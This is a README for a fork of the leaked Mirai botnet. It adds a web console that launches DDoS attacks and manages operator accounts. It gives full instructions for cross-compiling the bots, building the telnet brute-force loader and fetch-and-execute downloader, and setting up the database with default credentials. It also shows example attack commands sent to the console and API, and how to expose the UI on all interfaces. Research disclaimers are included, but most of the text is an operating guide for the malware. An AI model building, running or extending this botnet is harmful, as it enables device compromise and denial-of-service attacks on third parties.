# Mirai Source Code — Lab Research Fork

A complete, working fork of the leaked **Mirai botnet** source code (bot, CnC,
loader, downloader, tools), extended with a **production-quality inbuilt web UI**
for the CnC — written in Go, compiled into the CnC binary, and offering **full
console parity**: monitoring plus attack launching, account management and
history, all through the same server-side checks as the native admin console.

---

## ⚠️ CRITICAL DISCLAIMER

This repository contains the leaked source code of the **Mirai botnet**,
originally created to infect IoT devices and launch large-scale DDoS attacks.
This code is provided **strictly for cybersecurity research, reverse
engineering, malware analysis, and detection development purposes only**.

**Do not use this code to attack or scan any real devices or networks.
Unauthorized use is illegal and violates GitHub policy.**

**SECURITY NOTICE:** The
[zip file](https://www.virustotal.com/en/file/f10667215040e87dae62dd48a5405b3b1b0fe7dbbfbf790d5300f3cd54893333/analysis/1477822491/)
for this repo is identified by some AV programs as malware. Take caution.

Run everything only inside **isolated VMs / internal networks**. Never on a
public network or real device.

---

## 📋 Table of Contents

- [About Mirai](#-about-mirai)
- [Repository Structure](#-repository-structure)
- [Components](#-components)
  - [Bot (`mirai/bot`)](#-bot-miraibot)
  - [CnC Server (`mirai/cnc`)](#-cnc-server-miraicnc)
  - [Inbuilt Web UI (`mirai/cnc/webui_*`)](#-inbuilt-web-ui-miraicnc-webui_)
  - [Loader (`loader/`)](#-loader-loader)
  - [Downloader (`dlr/`)](#-downloader-dlr)
  - [Tools (`mirai/tools`)](#-tools-miraitools)
  - [Scripts (`scripts/`)](#-scripts-scripts)
- [Requirements](#-requirements)
- [Building](#-building)
- [Database Setup](#-database-setup)
- [Running the Lab](#-running-the-lab)
- [Web UI](#-web-ui)
- [Testing](#-testing)
- [Ports Reference](#-ports-reference)
- [Learning Use Cases](#-learning-use-cases)
- [Do NOT Use For](#-do-not-use-for)
- [References](#-references)
- [Credits](#-credits)
- [Acknowledgments](#-acknowledgments)

---

## 📌 About Mirai

Mirai is a malware botnet that infects Internet of Things (IoT) devices using
default or weak login credentials. Infected devices (bots) connect back to a
command-and-control (CnC) server, which can then direct them — historically for
large-scale DDoS attacks.

This fork keeps the original leaked code intact and adds:

- A **Go module** (`mirai/go.mod`) so the CnC builds with modern Go toolchains
- An **inbuilt web UI** for the CnC: a full console with real authentication
  against the real database, attack launching, account management, history,
  live updates over SSE, and a full test suite — **no mocks, no demo mode,
  zero edits to existing files**
- Complete documentation for every component (this README + `mirai/cnc/WEBUI.md`)

### High-level data flow

```
 IoT device ──telnet brute──▶ loader ──serves──▶ dlr ──downloads──▶ mirai bot
                                                                             │
                                              CnC :23 ◀──handshake/keepalive─┤
                                                │                            │
                                     admin console (telnet :23)              │
                                     API clients  (:101)                     │
                                     web UI       (:8080)                    │
                                                │                            │
                                           MySQL (users/history/whitelist)   │
                                                                             ▼
                                              attack commands (udp/syn/ack/…)
```

---

## 📁 Repository Structure

| Path | Description |
|------|-------------|
| `mirai/` | Core: bot + CnC server + tools + build script |
| `mirai/bot/` | Bot source (C) — scanner, killer, attack modules, protocol |
| `mirai/cnc/` | CnC server (Go) — admin console, API, database, **web UI** |
| `mirai/cnc/webui_*.go` | Inbuilt web UI sources (auth, server, status, hook, tests) |
| `mirai/cnc/webui_dist/` | Web UI static assets (embedded via `go:embed`) |
| `mirai/cnc/WEBUI.md` | Full web UI documentation |
| `mirai/tools/` | Helper utilities (encoder, test clients, scan listener) |
| `mirai/build.sh` | Builds CnC + cross-compiles the bot for all architectures |
| `mirai/prompt.txt` | Console prompt text used by the admin console |
| `mirai/go.mod`, `mirai/go.sum` | Go module definition (Go ≥ 1.16) |
| `loader/` | Telnet brute-force loader (serves dlr + bot binaries) |
| `dlr/` | Tiny per-architecture downloader payload |
| `scripts/` | Cross-compiler installer + database schema |
| `scripts/cross-compile.sh` | Installs dependencies and cross toolchains to `/etc/xcompile` |
| `scripts/db.sql` | MySQL schema (`users`, `history`, `whitelist`) |
| `ForumPost.txt` / `ForumPost.md` | Original 2016 leak post (raw / formatted) |
| `LICENSE.md` | License as included in the original leak (not official) |

---

## 🧩 Components

### Bot (`mirai/bot`)

The agent that runs on infected devices. Written in C, cross-compiled to ten
architectures (x86, MIPS, MIPSel, ARM v4/v5/v6, PowerPC, SPARC, m68k, SH4).

| File | Role |
|------|------|
| `main.c` | Entry point: CnC connection loop, handshake, command dispatch, killer + scanner threads |
| `scanner.c` | Telnet brute-forcer with the default-credential wordlist, vulnerability checks, and report callback |
| `killer.c` | Kills competing malware and (with `KILLER_REBIND_SSH`) rebinds sshd to a fixed port |
| `attack_tcp.c` / `attack_udp.c` / `attack_gre.c` / `attack_app.c` | DDoS attack implementations (SYN/ACK/stomp, UDP/VSE/UDP-plain, GRE-IP/Ethernet, DNS/HTTP) |
| `table.c` | XOR-obfuscated string table: CnC domain/port, scan report host, killer targets |
| `resolv.c` | Custom DNS resolver (no libc resolver dependency) |
| `checksum.c` | IP/TCP/UDP checksum helpers |
| `protocol.h` | Bot ↔ CnC wire protocol constants (handshake, keepalive, attack add/kill, etc.) |
| `rand.c`, `util.c` | PRNG and utilities |

Bot ↔ CnC handshake (see `main.c`): 4-byte header `\x00\x00\x00\x01`, then a
length-prefixed source/ID string; the CnC's `initialHandler` on port 23
multiplexes this handshake against the interactive admin login.

### CnC Server (`mirai/cnc`)

The command-and-control server, written in Go (single `package main`).

| File | Role |
|------|------|
| `main.go` | Listens on `:23` (bots + admin console) and `:101` (API); DB connection setup |
| `admin.go` | Telnet admin console: login (`database.TryLogin`), `adduser`, `botcount`, attack commands, `exit`/`quit` |
| `api.go` | Line-based API on port 101: `api_key|command` (optional `-N` bot-count prefix) |
| `attack.go` | Attack definitions and flag parsing (`udp`, `vse`, `dns`, `syn`, `ack`, `stomp`, `greip`, `greeth`, `udpplain`, `http` + `len`, `rand`, `tos`, `ttl`, `sport`, `dport`, …) via `go-shellwords` |
| `bot.go` | Per-bot connection: handshake, keepalives, forwarding attack/kill commands, `Bot{uid, version, source}` |
| `clientList.go` | Concurrent client registry with `Count()` / `Distribution()` accessors |
| `database.go` | MySQL access: `TryLogin`, `CheckApiCode`, user/history/whitelist queries |
| `constants.go` | ASCII-art console banner |
| `webui_hook.go`, `webui_server.go`, `webui_auth.go`, `webui_status.go`, `webui_control.go`, `webui_test.go` | **Inbuilt web UI** (see below) |
| `prompt.txt` | Admin console prompt text |

Database connection defaults (in `main.go`): `root` / `password` @
`127.0.0.1`, database `mirai`.

### Inbuilt Web UI (`mirai/cnc/webui_*`)

A **production-quality full console compiled into the CnC binary** — new files
only, zero changes to any existing file. Full details in
**[`mirai/cnc/WEBUI.md`](mirai/cnc/WEBUI.md)**.

- **Real everything**: login via the real `database.TryLogin`, bot counts from
  the real `clientList`, attacks through the real `NewAttack`/`Build` +
  `CanLaunchAttack` + whitelist + `QueueBuf` pipeline, accounts via the real
  `CreateUser` — no mocks and no demo mode anywhere
- **Monitoring**: dashboard (bot count + source distribution, DB
  latency/health, console & webui uptime), activity event feed, live updates
  via Server-Sent Events with REST fallback, embedded self-contained dark UI
  (no CDNs)
- **Full control (same as the telnet console)**: attack launcher with the
  complete type/flag catalog, `-N` bot-count and `@category` targeting,
  `adduser` wizard, account list, attack history (admin: all users, user: own),
  cooldown/duration/whitelist enforcement identical to the native console
- **Security**: server-side sessions (HttpOnly, SameSite=Strict, idle 30 m /
  absolute 12 h), per-IP login rate limiting (10/min → `429`), Origin/CSRF
  checks, strict CSP + security headers, panic recovery, graceful shutdown
- **Config**: `WEBUI_ENABLED` (default `1`), `WEBUI_ADDR` (default
  `127.0.0.1:8080`)
- **Tests**: `go test ./cnc` — 17 tests covering auth flows, rate limiting,
  CSRF, status/events, SSE, static serving + headers + SPA fallback, idle
  expiry, event-log bounds, panic recovery, attack launch validation and
  controller outcomes, account management, scoped history, and real
  `clientList` integration

### Loader (`loader/`)

The propagator: brute-forces telnet with default credentials, drops the `dlr`
payload, then fetches and executes the bot for the device's architecture.

- `src/main.c` — argument/asset setup, stats thread
- `src/server.c` — HTTP/TFTP-ish serving of payloads to the victim
- `src/connection.c`, `src/telnet_info.c` — telnet negotiation and state
- `src/binary.c` — picks the right `dlr.<arch>` from `bins/`
- `src/util.c` — helpers (checksums, randoms)
- `bins/` — prebuilt `dlr.*` payloads for each architecture
- `build.sh` — `gcc -static -O3 -lpthread src/*.c -o loader`
- `build.debug.sh` — debug variant

### Downloader (`dlr/`)

A tiny, statically-linked first-stage payload (`main.c`) that phones home to
`HTTP_SERVER` (hardcoded `127.0.0.1` — change before lab use), receives the
bot binary, and executes it. Built per architecture by `dlr/build.sh` into
`dlr/release/` (arm, arm7, x86, m68k, mips, mpsl, ppc, sh4, spc).

### Tools (`mirai/tools`)

| Tool | Purpose |
|------|---------|
| `enc.c` | Encoder used to generate the XOR-obfuscated entries in `table.c` |
| `badbot.c` | Malformed-bot test client for exercising the CnC parser |
| `nogdb.c` | Anti-debugging helper |
| `single_load.c`, `wget.c` | Small payload-download helpers |
| `scanListen.go` | Listener on port `48101` that receives scanner reports from bots (built by `mirai/build.sh`) |

### Scripts (`scripts/`)

| Script | Purpose |
|--------|---------|
| `cross-compile.sh` | (root required) installs `mysql`, `gcc`, `golang`, `electric-fence` and sets up cross toolchains under `/etc/xcompile` |
| `db.sql` | MySQL schema: `users` (credentials, limits, `admin`, `api_key`), `history` (attack log), `whitelist` (net prefixes) |
| `images/` | Screenshot assets |

---

## 🔧 Requirements

On a **Linux host** (lab VM recommended):

**Build time**

- `gcc`, `make`, `build-essential`
- Go ≥ 1.16 (module mode) — the CnC also still builds in legacy GOPATH mode
- Cross toolchains for the bot targets (see `scripts/cross-compile.sh`,
  installed under `/etc/xcompile`)
- `mysql-server` / `mysql-client` (runtime dependency of the CnC)
- `electric-fence` (optional, memory debugging)

**Runtime**

- MySQL server reachable at `127.0.0.1:3306` with the schema from
  `scripts/db.sql`

**Additional resources**

- Original leak post: `ForumPost.txt` or formatted [ForumPost.md](ForumPost.md)

---

## 🔨 Building

### 1. Install cross-compilation toolchains

```bash
sudo ./scripts/cross-compile.sh
```

Installs packages and cross compilers (armv4l/armv5l/armv6l, mips/mipsel,
powerpc, sparc, m68k, sh4, i586) into `/etc/xcompile`.

### 2. Build the CnC + bot (release)

```bash
cd mirai
./build.sh release telnet     # or: ./build.sh release ssh
```

This produces:

- `release/cnc` — the CnC server (**includes the web UI**)
- `release/mirai.<arch>` — scanner bots for all ten architectures
  (x86, mips, mpsl, arm, arm5n, arm7, ppc, spc, m68k, sh4)
- `release/miraint.<arch>` — variant built without the telnet/ssh flags
- `release/scanListen` — scanner report listener

Debug build (with `-DDEBUG`, unstripped, plus `enc`/`nogdb`/`badbot`):

```bash
./build.sh debug telnet
```

### 3. Build the loader and downloader

```bash
cd loader && ./build.sh          # → loader/loader
cd dlr && ./build.sh             # → dlr/release/dlr.<arch>
```

### 4. Build / test the CnC alone (Go)

```bash
cd mirai
go build -o release/cnc cnc/*.go # same command build.sh uses
go test ./cnc                    # web UI test suite (17 tests)
```

---

## 🗄 Database Setup

```bash
sudo mysql < scripts/db.sql
sudo mysql -e "ALTER USER 'root'@'localhost' IDENTIFIED BY 'password'; FLUSH PRIVILEGES;"
```

(Or match whatever credentials you put in `mirai/cnc/main.go` —
`DatabaseAddr`, `DatabaseUser`, `DatabasePass`, `DatabaseTable`.)

Tables:

| Table | Purpose |
|-------|---------|
| `users` | Console/web UI accounts (`username`, `password`, `admin`, `max_bots`, `duration_limit`, `cooldown`, `api_key`, billing fields) |
| `history` | Log of launched attacks per user |
| `whitelist` | IP prefixes excluded from scanning |

Create your first admin:

```sql
INSERT INTO users (username, password, admin, max_bots, last_paid, cooldown, intvl)
VALUES ('root', 'password', 1, -1, 0, 0, 30);
```

---

## 🖥 Running the Lab

> Isolated VMs / internal networking only.

1. **Start MySQL** with the schema above.
2. **Start the CnC** (port 23 needs root or `CAP_NET_BIND_SERVICE`):

   ```bash
   cd mirai
   sudo ./release/cnc
   ```

   Log line: `Mysql DB opened`, then the web UI starts automatically
   (default `127.0.0.1:8080`).

3. **Admin console** (same port as bot registration — the CnC multiplexes):

   ```bash
   telnet 127.0.0.1 23        # or: nc 127.0.0.1 23
   ```

   Log in with your `users` row, then use `botcount`, `adduser`, attack
   commands (e.g. `udp <target> <duration> …`), `exit`/`quit`. Optional
   prefixes: `-<N>` limits the bot count for one command, `@<category>`
   targets a bot source category (admin only). Attacks are checked against
   `whitelist` and per-user limits (`CanLaunchAttack`).

4. **API** (port 101):

   ```bash
   echo 'API_KEY|udp 192.0.2.1 60' | nc 127.0.0.1 101
   # optional bot-count prefix:  API_KEY|-100 udp 192.0.2.1 60
   ```

5. **Web UI**: open `http://127.0.0.1:8080/` and log in with the same
   credentials (see next section).

6. **Bots**: run built `mirai.<arch>` binaries inside virtual IoT devices, or
   use the loader against lab hosts. Scan reports (if enabled) go to
   `scanListen` on port `48101`.

---

## 🌐 Web UI

Quick summary — full documentation: **[`mirai/cnc/WEBUI.md`](mirai/cnc/WEBUI.md)**.

```bash
sudo WEBUI_ADDR=0.0.0.0:8080 ./release/cnc   # expose on all interfaces
```

| Variable | Default | Meaning |
|----------|---------|---------|
| `WEBUI_ENABLED` | `1` | `0` disables the web UI entirely |
| `WEBUI_ADDR` | `127.0.0.1:8080` | Listen address |

**API surface** (JSON; `POST` requires matching `Origin`):

| Method | Path | Description |
|--------|------|-------------|
| `POST` | `/api/login` | Real-credential login → session cookie |
| `POST` | `/api/logout` | Destroy session |
| `GET` | `/api/me` | Current user |
| `GET` | `/api/status` | Bots, distribution, DB health, uptime |
| `GET` | `/api/events` | Activity events (`?since=<seq>`) |
| `GET` | `/api/stream` | SSE live updates (`status` / `log` events) |
| `GET` | `/` | Embedded SPA shell + assets |

Auth answers: `401` bad credentials/no session · `403` Origin mismatch ·
`429` rate-limited · `503` database unreachable.

---

## ✅ Testing

```bash
cd mirai
go test ./cnc              # web UI suite
go test -v -run TestWebui ./cnc
```

All three build modes are verified:

```bash
go build -o /tmp/cnc ./cnc                # module/package build
go build -o /tmp/cnc cnc/*.go             # build.sh file-list style
GO111MODULE=off GOPATH=... go build cnc/*.go   # legacy GOPATH build
```

End-to-end verification performed in this fork: real CnC binary + MySQL
protocol test server + simulated devices speaking the real handshake —
unauthenticated `401` → real-credential login `200` → live dashboard (bot
counts and distribution) → SSE events → attack launch through the full
server-side pipeline (validated, limited, cooldown-enforced, and **delivered
to a bot socket**) → account creation with a real `TryLogin` round-trip →
telnet console regression (`botcount` matches the web UI exactly).

---

## 🔌 Ports Reference

| Port | Protocol | Service |
|------|----------|---------|
| `23/tcp` | Mirai handshake + telnet | Bot registration **and** admin console (multiplexed by `initialHandler`) |
| `101/tcp` | line protocol | API (`api_key\|command`) |
| `8080/tcp` | HTTP | Inbuilt web UI (configurable via `WEBUI_ADDR`) |
| `3306/tcp` | MySQL | Database (`mirai` schema) |
| `48101/tcp` | Mirai scan report | `scanListen` listener |

---

## 📚 Learning Use Cases

You can use this source code to:

- Understand how botnets spread through weak/default credentials
- Reverse-engineer malware behaviour and CnC protocols
- Write intrusion-detection rules (YARA, Snort, Suricata)
- Develop antivirus and botnet defenses
- Study CnC-to-bot protocol and build simulators (as this fork's test lab does)
- Study secure web-console design (the inbuilt web UI: sessions, rate
  limiting, CSP, SSE, test coverage) applied to a real legacy codebase

## ❌ Do NOT Use For

- Scanning or infecting real IoT devices
- DDoS attacks
- Deploying the bot to the public internet

Any such use is illegal and against GitHub policy.

---

## 📚 References

- [Original Leak on Hackforums (2016)](https://hackforums.net/showthread.php?tid=5420472)
- [DDoS Analysis of Mirai by MalwareMustDie](https://blog.malwaremustdie.org/2016/10/mmd-0056-2016-new-mirai-elf-botnet.html)
- [US-CERT Alert TA16-288A](https://www.cisa.gov/news-events/alerts/2016/10/14/alert-ta16-288a)

## 👨‍💻 Credits

**Original Author:** [Anna-senpai](https://hackforums.net/showthread.php?tid=5420472)
— original Mirai botnet source code leak (2016).
*Note: the original forum appears to be inactive as of now.*

## 🙏 Acknowledgments

- [Pushpenderrathore](https://github.com/Pushpenderrathore) — improved README
  structure and comprehensive documentation that made this educational
  resource more accessible for cybersecurity research.
- This fork adds the inbuilt Go web UI, Go module packaging, documentation,
  and the lab/E2E verification harness on top of the original leak.
